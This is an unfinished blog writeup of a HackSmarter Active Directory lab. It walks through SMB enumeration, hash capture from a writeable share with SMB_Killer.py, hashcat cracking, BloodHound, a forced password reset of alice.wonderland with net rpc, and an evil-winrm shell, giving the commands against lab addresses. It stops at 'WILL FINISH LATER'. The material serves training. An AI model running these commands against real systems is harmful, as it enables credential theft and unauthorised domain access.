---
layout: post
title: "[Room Name] Writeup"
date: 2026-11-16
categories: [HackSmarter]
tags: [writeup, AD]
---

Technical overview for the [Room Name] HackSmarter room. Room here: [room url]

## Enumeration

Scanning:
```bash
rustscan -a 10.1.60.128 -- -A > scan.txt
```

I have been using `rustscan` more, in scenarios where loudness doesn't matter the speed of `rustscan` is really nice.

What it does:
- `rustscan` - the tool
- `-a` - all ports
- `192.x.x.x` - the target
- `--` - pass the cmd into nmap
- `-A` - the full intensive scan with nmap
- `> scan.txt` - redirect the output into a file for future reference

Key Findings from Scanning:
- Port 53 (DNS): A standard DNS service.
- Port 88 (Kerberos): The Kerberos authentication protocol
- Port 135 (MSRPC), 139 (NetBIOS), 445 (SMB): These ports are all related to Microsoft Windows networking and the Server Message Block (SMB) protocol. The presence of these ports indicates a strong possibility of an Active Directory environment.
- Port 3389 (RDP): The Remote Desktop Protocol, which allows for remote control of the machine.
- Domain Name: The scan identifies the domain name as hack.smarter.
- Hostname: The hostname is identified as DC01.hack.smarter.

In order to interact with the environment, we need to update our hosts file:

```bash
sudo vim /etc/hosts

cat /etc/hosts
...
10.1.60.128 hack.smarter
10.1.60.128 DC01.hack.smarter
```
We can begin!

## SMB Enumeration

Based off our findings, starting with SMB is a good first point.

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ smbclient -L //hack.smarter
Password for [WORKGROUP\kali]:

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        Share           Disk
        SYSVOL          Disk      Logon server share
```
Nice, we can see some available shares, open to anonymous access!

Next, we check out the Share one:

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ smbclient //hack.smarter/Share
Password for [WORKGROUP\kali]:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Mon Sep 15 18:59:57 2025
  ..                                DHS        0  Fri Sep  5 23:46:21 2025

                31292671 blocks of size 4096. 27263947 blocks available
smb: \>
```

lets see if we can write to it!

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ touch test.txt

┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ smbclient //hack.smarter/share
Password for [WORKGROUP\kali]:
Try "help" to get a list of possible commands.
smb: \> put test.txt
putting file test.txt as \test.txt (0.0 kB/s) (average 0.0 kB/s)
smb: \> dir
  .                                   D        0  Mon Nov 16 00:06:40 2026
  ..                                DHS        0  Fri Sep  5 23:46:21 2025
  test.txt                            A        0  Mon Nov 16 00:06:40 2026

                31292671 blocks of size 4096. 27263801 blocks available
smb: \>
```
As we can see, it is writeable -- meaning that we can try and steal an authenticated user's hash!

## Leveraging a Writeable Share

Tool: [`SMB_Killer.py`](https://github.com/overgrowncarrot1/SMB_Killer)

Command Syntax: 
```bash
python3 SMB_Killer.py -r [LISTENTER-IP] -l [TARGET-IP] -d hack.smarter -i tun0 -a Share -U '' -P '' -A
```
Explanation:
`-r` - The remote target's IP address.
`-l` - The attacker's listening IP address (your VPN IP).
`-d` - The Active Directory domain name.
`-i` - The attacker's network interface (e.g., tun0 for a VPN).
`-s` - The writable SMB share name (in this case, share).
`-A` - A flag to use all available attack methods (various file types).
Result: A hash for the user Bob.Ross is captured. The hash format is `NTLMv2`.

Useage:

```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain/SMB_Killer]
└─$ python3 SMB_Killer.py -r 10.1.60.128 -l 10.200.97.254 -d hack.smarter -i tun0 -a Share -U '' -P '' -A
```

<img width="1246" height="720" alt="image" src="https://github.com/user-attachments/assets/0a90c1af-e734-4e1d-af52-b0db0ab1fc58" />

<img width="1462" height="805" alt="image" src="https://github.com/user-attachments/assets/bdbcbb9d-0937-4e76-acaa-566627c1334a" />

We got a ntlm hash for Bob.Ross!

## Hash Cracking with Hashcat

Take one of those hashes we got from SMBKiller, and crack it with hashcat:
```bash
┌──(kali㉿DESKTOP-1RNID3L)-[~/Documents/HackSmarter/ShareThePain]
└─$ hashcat bobross.hash /usr/share/wordlists/rockyou.txt bobross.hash
```

<img width="1455" height="272" alt="image" src="https://github.com/user-attachments/assets/0817032d-6715-4b38-93c1-61f300aa5303" />

Nice!

Lets verify it worked, NetExec is a powerful tool for this purpose:

Command:
```bash
netexec smb hack.smarter -u bob.ross -p <password> --shares
```

Explanation:
`netexec` - The NetExec utility (formerly known as CrackMapExec).
`smb` - Specifies the protocol to use.
`hack.smarter` - The target domain.
`-u bob.ross` - The username to authenticate with.
`-p <password>` - The clear-text password obtained from cracking the hash.
`--shares` - A module that attempts to list shares on the target, which is a good way to verify credentials.

<img width="1405" height="728" alt="image" src="https://github.com/user-attachments/assets/ec919ab9-1bf4-4367-8615-11f66a517e40" />

A successful login is confirmed, signifying that the Bob Ross user account is compromised.

## Loot Collection with Bloodhound

The goal is to find a path from the `Bob.Ross` user to the `Domain Admins` group.

[Loot collection:](https://www.netexec.wiki/ldap-protocol/bloodhound-ingestor)
```bash
nxc ldap <ip> -u user -p pass --bloodhound --collection All
```

I won't explain every command going further, but I will try to link resources that may be useful to learn more about them. In pen-testing a lot of the learning comes from doing, and even the best hackers and programmers have to look up syntax all the time!

<img width="1154" height="210" alt="image" src="https://github.com/user-attachments/assets/a82129b0-c089-49e7-8ef5-35b4c1e83541" />

Had a error with resolving the DC, lets try again:

<img width="1146" height="224" alt="image" src="https://github.com/user-attachments/assets/97fe40b1-26d8-480c-bb86-1e953ecbc1b2" />

Nice, time to injest into

## Bloodhound

<img width="1162" height="711" alt="image" src="https://github.com/user-attachments/assets/72ff7a34-5d65-4930-bbaa-ea38038739f9" />

<img width="428" height="164" alt="image" src="https://github.com/user-attachments/assets/5337f234-bdbb-4ffd-9d32-1a13f7e6f2fe" />

Nice, we have the graph to explore now.

Back to what I said before, "The goal is to find a path from the `Bob.Ross` user to the `Domain Admins` group."

Lets check out the graph, starting at bob.ross:

<img width="1530" height="534" alt="image" src="https://github.com/user-attachments/assets/df53592f-1e91-41dc-b793-b8284fb3123d" />

Cool, with outbound object control over Alice, we can get further into their domain!

## Alice Password Change

We will be following this:

<img width="372" height="186" alt="image" src="https://github.com/user-attachments/assets/22786914-37b6-4be0-a372-97dee5676018" />

For our purposes:

```bash
net rpc password "alice.wonderland" "newPassword123" -U "hack.smarter"/"Bob.Ross"%'<password>' -S "10.1.60.128"
```

<img width="1319" height="285" alt="image" src="https://github.com/user-attachments/assets/3d2805ee-e6c9-4e0d-bdbc-214bcc25fb28" />

Alice.Wonderland has been compromised!

## Evil-WinRM

<img width="1492" height="485" alt="image" src="https://github.com/user-attachments/assets/87eee6e7-387d-4220-ab03-22a19451cad8" />

We can see that as alice is a member of the remote management group. "Members of this group can access WMI resources over management protocols (such as WS-Management via the Windows Remote Management service). This applies only to WMI namespaces that grant access to the user."

Tool: [Evil-WinRM](https://github.com/hackplayers/evil-winrm)

Command:
```bash
evil-winrm -u alice.wonderland -p newPassword123 -i dc01.hack.smarter
```
Explanation:
`-u` - The username to authenticate as.
`-p` - The password for the user.
`-i` - The hostname or IP of the target machine.

```bash
                                                                                                                                                                   
┌──(kali㉿kali)-[~/Documents/HackSmarter/ShareThePain]
└─$ evil-winrm -u alice.wonderland -p 'newPassword123' -i dc01.hack.smarter
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\alice.wonderland\Documents>
```

Lets look for the user flag!

<img width="854" height="610" alt="image" src="https://github.com/user-attachments/assets/f5a38462-d23b-4730-ba02-809e783985f0" />

Nice, we also found a .ssh file, might be useful later!

WILL FINISH LATER

## Notes

This was a part of the "Hack With Me: Active Directory" module from HackSmarter, i'd highly recommend their content, both free and paid!

Thank you for reading!
